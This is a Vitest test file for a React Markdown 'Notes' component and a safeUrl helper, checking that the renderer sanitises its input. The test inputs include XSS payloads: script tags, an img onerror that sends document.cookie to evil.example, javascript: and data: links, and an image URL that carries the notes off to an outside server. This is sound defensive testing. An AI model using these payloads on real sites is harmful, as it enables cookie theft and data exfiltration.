import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { Notes, safeUrl } from './Notes.tsx';

const render = (markdown: string) => renderToStaticMarkup(<Notes markdown={markdown} />);

describe('Notes', () => {
  it('renders Markdown structure', () => {
    const html = render(
      '# 개요\n\n- **프로세스**: 실행 중인 프로그램\n\n| 항목 | 값 |\n|---|---|\n| 쪽 | 12 |\n\n`code`',
    );
    expect(html).toContain('<h1>개요</h1>');
    expect(html).toContain('<strong>프로세스</strong>');
    expect(html).toContain('<table>');
    expect(html).toContain('<td>12</td>');
    expect(html).toContain('<code>code</code>');
  });

  it('shows HTML written in the notes as text and creates no element from it', () => {
    const html = render(
      [
        'before <script>alert(document.cookie)</script> after',
        '',
        '<img src=x onerror="fetch(\'https://evil.example/?c=\'+document.cookie)">',
        '',
        '<iframe src="https://evil.example"></iframe>',
        '',
        '<a href="javascript:alert(1)" onclick="alert(2)">click</a>',
        '',
        '<style>body{display:none}</style>',
        '',
        '<form action="https://evil.example"><input name="key"></form>',
      ].join('\n'),
    );
    // Every element in the output, with its attributes: the wrapper and paragraphs, nothing else.
    const elements = html.match(/<[a-z][^>]*>/g) ?? [];
    expect(new Set(elements)).toEqual(new Set(['<div class="notes">', '<p>']));
    // The author's text is still there to read, escaped.
    expect(html).toContain('&lt;script&gt;alert(document.cookie)&lt;/script&gt;');
  });

  it('never loads an image: an image address can carry the notes to another server', () => {
    const html = render('![secret](https://evil.example/pixel?notes=everything)\n\n![](data:image/png;base64,AAAA)');
    expect(html).not.toContain('<img');
    expect(html).not.toContain('evil.example');
    expect(html).toContain('[그림: secret]');
  });

  it('keeps only http(s) link targets and opens them without a referrer or an opener', () => {
    const html = render(
      [
        '[ok](https://example.org/a?b=1)',
        '[js](javascript:alert(1))',
        '[JS](JaVaScRiPt:alert(1))',
        '[data](data:text/html,<script>alert(1)</script>)',
        '[vb](vbscript:msgbox(1))',
        '[local](/api/auth/logout)',
        '<https://example.org/auto>',
        '[ref]: javascript:alert(3)',
        '[ref]',
      ].join('\n\n'),
    );
    const hrefs = [...html.matchAll(/href="([^"]*)"/g)].map((m) => m[1]);
    expect(hrefs).toEqual(['https://example.org/a?b=1', 'https://example.org/auto']);
    expect(html).not.toMatch(/javascript:|vbscript:|data:text/i);
    for (const anchor of html.match(/<a [^>]*>/g) ?? []) {
      expect(anchor).toContain('target="_blank"');
      expect(anchor).toContain('rel="noopener noreferrer nofollow"');
    }
    // A link whose target was dropped keeps its words.
    expect(html).toContain('<span>js</span>');
  });
});

describe('safeUrl', () => {
  it('accepts absolute http and https only', () => {
    expect(safeUrl('https://example.org/x')).toBe('https://example.org/x');
    expect(safeUrl(' HTTP://example.org ')).toBe('HTTP://example.org');
    for (const url of [
      'javascript:alert(1)',
      ' javascript:alert(1)',
      'data:text/html,x',
      '//evil.example',
      '/path',
      'mailto:a@b.c',
      'file:///etc/passwd',
      '',
    ]) {
      expect(safeUrl(url), url).toBe('');
    }
  });
});

describe('highlight', () => {
  it('marks ==guessed blanks== and leaves code and stray signs alone', () => {
    const html = render('지구는 ==구형==이다. a == b, `==x==`');
    expect(html).toContain('지구는 <mark>구형</mark>이다. a == b, <code>==x==</code>');
  });
});
